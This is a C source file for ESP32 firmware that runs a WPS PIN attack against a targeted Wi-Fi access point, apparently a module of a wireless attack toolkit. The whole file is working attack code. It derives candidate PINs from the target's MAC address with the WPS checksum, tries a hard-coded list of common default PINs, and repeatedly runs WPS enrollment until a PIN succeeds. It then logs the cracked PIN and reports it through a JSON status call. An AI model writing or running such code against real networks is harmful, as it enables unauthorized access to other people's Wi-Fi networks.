#include "wps_attack.h"
#include "esp_event.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "esp_wps.h"
#include "wifi_manager.h"
#include "freertos/FreeRTOS.h"
#include "freertos/event_groups.h"
#include "freertos/task.h"
#include <stdio.h>
#include <string.h>

static const char *TAG = "wps_atk";

static volatile bool s_running = false;
static TaskHandle_t s_task = NULL;

/* Attack state */
static volatile uint32_t s_pins_tried = 0;
static char s_current_pin[9] = {0};
static bool s_success = false;
static char s_cracked_pin[9] = {0};
static uint8_t s_target_bssid[6] = {0};
static uint8_t s_target_channel = 1;

#define WPS_OK_BIT BIT0
#define WPS_FAIL_BIT BIT1
#define WPS_TIMEOUT_BIT BIT2

static EventGroupHandle_t s_wps_events = NULL;
static bool s_event_handler_registered = false;

static const char *common_pins[] = {
    "12345670", "00000000", "01234567", "11111111", "22222222",
    "33333333", "44444444", "55555555", "66666666", "77777777",
    "88888888", "99999999", "12340000", "00005678", "20172017",
    "46264848", "76229909", "62327145", "10246801", "57470245",
    "85214369", "48563297", "63012345", "98765432", "14755210",
    "04595498", "24681357", "13572468",
};

#define NUM_COMMON_PINS (sizeof(common_pins) / sizeof(common_pins[0]))

static void generate_bssid_pins(const uint8_t *bssid, char pins[][9],
                                int *count) {
  *count = 0;

  uint32_t mac_val = ((uint32_t)bssid[3] << 16) | ((uint32_t)bssid[4] << 8) |
                     bssid[5];
  uint32_t pin7 = mac_val % 10000000;

  uint32_t accum = 0;
  uint32_t t = pin7;
  t *= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  uint8_t checksum = (10 - (accum % 10)) % 10;

  snprintf(pins[*count], 9, "%07lu%d", (unsigned long)pin7, checksum);
  (*count)++;

  uint32_t mac_val2 = ((uint32_t)bssid[2] << 16) | ((uint32_t)bssid[4] << 8) |
                      bssid[5];
  pin7 = mac_val2 % 10000000;
  t = pin7;
  t *= 10;
  accum = 0;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  checksum = (10 - (accum % 10)) % 10;

  snprintf(pins[*count], 9, "%07lu%d", (unsigned long)pin7, checksum);
  (*count)++;

  uint32_t serial = ((uint32_t)bssid[0] << 24) | ((uint32_t)bssid[1] << 16) |
                    ((uint32_t)bssid[4] << 8) | bssid[5];
  pin7 = serial % 10000000;
  t = pin7;
  t *= 10;
  accum = 0;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  t /= 10;
  accum += 1 * (t % 10);
  t /= 10;
  accum += 3 * (t % 10);
  checksum = (10 - (accum % 10)) % 10;

  snprintf(pins[*count], 9, "%07lu%d", (unsigned long)pin7, checksum);
  (*count)++;
}

static void wps_event_handler(void *arg, esp_event_base_t event_base,
                              int32_t event_id, void *event_data) {
  if (event_base != WIFI_EVENT || s_wps_events == NULL) {
    return;
  }

  switch (event_id) {
  case WIFI_EVENT_STA_WPS_ER_SUCCESS:
    xEventGroupSetBits(s_wps_events, WPS_OK_BIT);
    break;
  case WIFI_EVENT_STA_WPS_ER_FAILED:
    xEventGroupSetBits(s_wps_events, WPS_FAIL_BIT);
    break;
  case WIFI_EVENT_STA_WPS_ER_TIMEOUT:
    xEventGroupSetBits(s_wps_events, WPS_TIMEOUT_BIT);
    break;
  default:
    break;
  }
}

static void ensure_wps_events(void) {
  if (s_wps_events == NULL) {
    s_wps_events = xEventGroupCreate();
  }
  if (!s_event_handler_registered) {
    esp_event_handler_register(WIFI_EVENT, ESP_EVENT_ANY_ID, wps_event_handler,
                               NULL);
    s_event_handler_registered = true;
  }
}

static bool try_wps_pin(const char *pin) {
  strncpy(s_current_pin, pin, 8);
  s_current_pin[8] = '\0';

  ESP_LOGI(TAG, "Trying PIN: %s (attempt #%lu)", pin,
           (unsigned long)(s_pins_tried + 1));

  ensure_wps_events();
  xEventGroupClearBits(s_wps_events, WPS_OK_BIT | WPS_FAIL_BIT | WPS_TIMEOUT_BIT);

  /* Point STA at the target AP (BSSID lock) on the target channel */
  wifi_config_t sta_cfg = {0};
  memcpy(sta_cfg.sta.bssid, s_target_bssid, 6);
  sta_cfg.sta.bssid_set = true;
  sta_cfg.sta.channel = s_target_channel;
  esp_wifi_set_config(WIFI_IF_STA, &sta_cfg);
  esp_wifi_set_channel(s_target_channel, WIFI_SECOND_CHAN_NONE);

  esp_wps_config_t wps_cfg = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
  strncpy(wps_cfg.pin, pin, 8);
  wps_cfg.pin[8] = '\0';

  esp_err_t err = esp_wifi_wps_enable(&wps_cfg);
  if (err != ESP_OK) {
    ESP_LOGW(TAG, "WPS enable failed: %s", esp_err_to_name(err));
    s_pins_tried++;
    return false;
  }

  err = esp_wifi_wps_start(0);
  if (err != ESP_OK) {
    ESP_LOGW(TAG, "WPS start failed: %s", esp_err_to_name(err));
    esp_wifi_wps_disable();
    s_pins_tried++;
    return false;
  }

  EventBits_t bits = 0;
  for (int wait = 0; wait < 50 && s_running; wait++) {
    bits = xEventGroupWaitBits(s_wps_events,
                               WPS_OK_BIT | WPS_FAIL_BIT | WPS_TIMEOUT_BIT,
                               pdTRUE, pdFALSE, pdMS_TO_TICKS(200));
    if (bits & (WPS_OK_BIT | WPS_FAIL_BIT | WPS_TIMEOUT_BIT)) {
      break;
    }
  }

  esp_wifi_wps_disable();
  s_pins_tried++;

  if (bits & WPS_OK_BIT) {
    ESP_LOGW(TAG, "WPS PIN CRACKED: %s", pin);
    strncpy(s_cracked_pin, pin, 8);
    s_cracked_pin[8] = '\0';
    return true;
  }

  return false;
}

static void wps_attack_task(void *pvParam) {
  ESP_LOGI(TAG, "WPS attack started against %02X:%02X:%02X:%02X:%02X:%02X CH%d",
           s_target_bssid[0], s_target_bssid[1], s_target_bssid[2],
           s_target_bssid[3], s_target_bssid[4], s_target_bssid[5],
           s_target_channel);

  wifi_mode_t mode;
  esp_wifi_get_mode(&mode);
  if (mode != WIFI_MODE_APSTA) {
    esp_wifi_set_mode(WIFI_MODE_APSTA);
  }

  esp_wifi_set_channel(s_target_channel, WIFI_SECOND_CHAN_NONE);

  ESP_LOGI(TAG, "Phase 1: Trying BSSID-derived PINs...");
  char derived_pins[5][9];
  int derived_count = 0;
  generate_bssid_pins(s_target_bssid, derived_pins, &derived_count);

  for (int i = 0; i < derived_count && s_running && !s_success; i++) {
    if (try_wps_pin(derived_pins[i])) {
      s_success = true;
      break;
    }
    for (int d = 0; d < 100 && s_running; d++) {
      vTaskDelay(pdMS_TO_TICKS(100));
    }
  }

  if (!s_success && s_running) {
    ESP_LOGI(TAG, "Phase 2: Trying common PINs...");
    for (int i = 0; i < (int)NUM_COMMON_PINS && s_running && !s_success; i++) {
      if (try_wps_pin(common_pins[i])) {
        s_success = true;
        break;
      }
      for (int d = 0; d < 100 && s_running; d++) {
        vTaskDelay(pdMS_TO_TICKS(100));
      }
    }
  }

  if (s_success) {
    ESP_LOGW(TAG, "WPS PIN FOUND: %s after %lu attempts", s_cracked_pin,
             (unsigned long)s_pins_tried);
  } else {
    ESP_LOGI(TAG, "WPS attack finished. No PIN found after %lu attempts",
             (unsigned long)s_pins_tried);
  }

  s_running = false;
  wifi_manager_restore_ap_channel();
  s_task = NULL;
  vTaskDelete(NULL);
}

esp_err_t wps_attack_start(const uint8_t *bssid, uint8_t channel) {
  if (s_running) {
    ESP_LOGW(TAG, "WPS attack already running");
    return ESP_OK;
  }

  if (bssid == NULL) {
    return ESP_ERR_INVALID_ARG;
  }

  memcpy(s_target_bssid, bssid, 6);
  s_target_channel = channel ? channel : 1;
  s_pins_tried = 0;
  s_success = false;
  memset(s_current_pin, 0, sizeof(s_current_pin));
  memset(s_cracked_pin, 0, sizeof(s_cracked_pin));
  s_running = true;

  ensure_wps_events();

  if (xTaskCreate(wps_attack_task, "wps_atk", 4096, NULL, 5, &s_task) !=
      pdPASS) {
    s_running = false;
    return ESP_FAIL;
  }
  return ESP_OK;
}

esp_err_t wps_attack_stop(void) {
  if (!s_running)
    return ESP_OK;

  ESP_LOGI(TAG, "Stopping WPS attack...");
  s_running = false;
  esp_wifi_wps_disable();
  for (int i = 0; i < 50 && s_task != NULL; i++) {
    vTaskDelay(pdMS_TO_TICKS(100));
  }
  return ESP_OK;
}

bool wps_attack_is_running(void) { return s_running; }

cJSON *wps_attack_get_status(void) {
  cJSON *obj = cJSON_CreateObject();
  cJSON_AddBoolToObject(obj, "running", s_running);
  cJSON_AddNumberToObject(obj, "pinsTried", s_pins_tried);
  cJSON_AddStringToObject(obj, "currentPin",
                          s_current_pin[0] ? s_current_pin : "—");
  cJSON_AddBoolToObject(obj, "success", s_success);
  if (s_success) {
    cJSON_AddStringToObject(obj, "crackedPin", s_cracked_pin);
  }

  char bssid_str[18];
  snprintf(bssid_str, sizeof(bssid_str), "%02X:%02X:%02X:%02X:%02X:%02X",
           s_target_bssid[0], s_target_bssid[1], s_target_bssid[2],
           s_target_bssid[3], s_target_bssid[4], s_target_bssid[5]);
  cJSON_AddStringToObject(obj, "targetBssid", bssid_str);

  return obj;
}
